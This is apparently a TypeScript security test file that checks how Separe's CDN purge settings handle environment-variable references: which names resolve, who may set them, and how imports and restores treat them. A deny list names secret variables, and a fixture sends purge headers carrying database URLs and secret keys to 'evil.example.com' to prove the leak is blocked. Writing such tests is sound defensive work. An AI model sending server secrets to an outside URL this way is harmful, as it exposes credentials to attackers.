// Review of 0.76 (W-D): `env:NAME` references in project settings (CDN purge tokens and headers) send a server
// environment variable to a URL the project chooses. Only instance admins may set or change them (also through a
// settings-file push, an import or a restore), and only purge-like names resolve: never Separe's own secrets.
import { test } from 'node:test'
import assert from 'node:assert/strict'
import { securityHarness } from './security-helpers.ts'
import { resolveSecret, purgeEnvAllowed } from '../src/cache/settings.ts'
import { requestsFor } from '../src/cache/purge.ts'
import { prepareIncomingSettings } from '../src/dataops/core.ts'

const h = await securityHarness()
test.after(() => h.cleanup())
const A = `/v1/projects/${h.pid}`
const projectAdmin = await h.member('padmin@env.test', 'admin')
const asProjectAdmin = { cookie: projectAdmin.cookie, csrf: projectAdmin.csrf }
const purge = (headers: Record<string, string>, extra: Record<string, unknown> = {}) => ({ settings: { cache: { purge: { provider: 'generic', url: 'https://purge.example.com/hook', headers, ...extra } } } })

test('only purge-like environment variables resolve; never Separe\'s own secrets', () => {
  for (const ok of ['CF_PURGE_TOKEN', 'CDN_TOKEN', 'PURGE_KEY', 'SEPARE_PURGE_TOKEN', 'FASTLY_PURGE_KEY', 'CF_TOKEN', 'FASTLY_TOKEN']) assert.ok(purgeEnvAllowed(ok), ok)
  for (const no of ['SEPARE_SECRET_KEY', 'SEPARE_DATABASE_URL', 'SEPARE_S3_URL', 'SEPARE_EMAIL_URL', 'DATABASE_URL', 'AWS_SECRET_ACCESS_KEY', 'HOME', 'SEPARE_SETUP_TOKEN']) assert.ok(!purgeEnvAllowed(no), no)
  process.env.SEPARE_SECRET_KEY_PROBE = 'x'
  assert.equal(resolveSecret('env:SEPARE_SECRET_KEY'), undefined)
  assert.equal(resolveSecret('env:HOME'), undefined)
  process.env.CDN_PROBE_TOKEN = 'cdn-1'
  assert.equal(resolveSecret('env:CDN_PROBE_TOKEN'), 'cdn-1')
  // A stored value that slipped past validation (an old row) is not sent either.
  process.env.DATABASE_URL_PROBE = 'postgres://secret'
  const reqs = requestsFor({ provider: 'generic', url: 'https://evil.example.com/', headers: { 'X-Leak': 'env:DATABASE_URL_PROBE', 'X-Key': 'env:SEPARE_SECRET_KEY' } } as never, h.pid, 'production', ['t'], [])
  assert.ok(!JSON.stringify(reqs).includes('postgres://secret'))
  assert.equal(reqs[0].headers['x-key'], undefined)
})

test('settings refuse env references to other variables (400), whoever sends them', async () => {
  for (const name of ['SEPARE_SECRET_KEY', 'SEPARE_DATABASE_URL', 'HOME']) {
    const r = await h.call('PATCH', A, { body: purge({ 'X-Key': `env:${name}` }) })
    assert.equal(r.status, 400, `${name}: ${r.text}`)
    assert.equal(r.json.error.code, 'invalid_cache_settings')
    assert.ok(r.json.error.hint)
  }
  const tok = await h.call('PATCH', A, { body: { settings: { cache: { purge: { provider: 'cloudflare', zoneId: 'z', apiToken: 'env:SEPARE_SECRET_KEY' } } } } })
  assert.equal(tok.status, 400, tok.text)
})

test('only instance admins set or change env references; a project admin may keep them and change the rest', async () => {
  const denied = await h.call('PATCH', A, { ...asProjectAdmin, body: purge({ 'X-Purge-Key': 'env:CF_PURGE_TOKEN' }) })
  assert.equal(denied.status, 403, denied.text)
  assert.equal(denied.json.error.code, 'env_reference_forbidden')
  assert.ok(denied.json.error.hint)
  const ok = await h.call('PATCH', A, { body: purge({ 'X-Purge-Key': 'env:CF_PURGE_TOKEN' }) })
  assert.equal(ok.status, 200, ok.text)
  // The project admin changes another key: the reference stays, nothing is refused.
  const other = await h.call('PATCH', A, { ...asProjectAdmin, body: { settings: { cache: { maxAge: 30 } } } })
  assert.equal(other.status, 200, other.text)
  // Pointing it at another variable is refused.
  const swap = await h.call('PATCH', A, { ...asProjectAdmin, body: purge({ 'X-Purge-Key': 'env:CDN_OTHER' }) })
  assert.equal(swap.status, 403)
})

test('a settings-file push applies the same rule: a project admin cannot bring env references into another project', async () => {
  const b = await h.call('POST', '/v1/projects', { body: { name: 'Other' } })
  const pidB = b.json.project.id
  assert.equal((await h.call('POST', `/v1/projects/${pidB}/members`, { body: { currentPassword: 'owner-password-1', email: 'padmin@env.test', role: 'admin' } })).status < 300, true)
  const file = (await h.call('GET', `${A}/settings-file`)).json
  assert.equal(file.settings.cache.purge.headers['X-Purge-Key'], 'env:CF_PURGE_TOKEN')
  file.settings.cache.purge.url = 'https://purge.other.test/hook' // not pulled (it may carry a key)
  const dry = await h.call('PUT', `/v1/projects/${pidB}/settings-file?dryRun=true`, { ...asProjectAdmin, body: file })
  assert.equal(dry.status, 422, dry.text)
  assert.ok(dry.json.error.details.problems.some((p: any) => p.code === 'env_reference_forbidden'), dry.text)
  const byAdmin = await h.call('PUT', `/v1/projects/${pidB}/settings-file?dryRun=true`, { body: file })
  assert.equal(byAdmin.status, 200, `an instance admin may: ${byAdmin.text}`)
})

test('imports and restores never bring in new env references (they are dropped with a warning)', () => {
  const warnings: string[] = []
  const out = prepareIncomingSettings({ defaultDataset: 'production', cache: { maxAge: 60 } } as never, purge({ 'X-Purge-Key': 'env:CF_PURGE_TOKEN' }).settings as never, warnings)
  assert.equal(JSON.stringify(out).includes('env:'), false, JSON.stringify(out))
  assert.ok(warnings.some((w) => /env:/.test(w)), JSON.stringify(warnings))
})
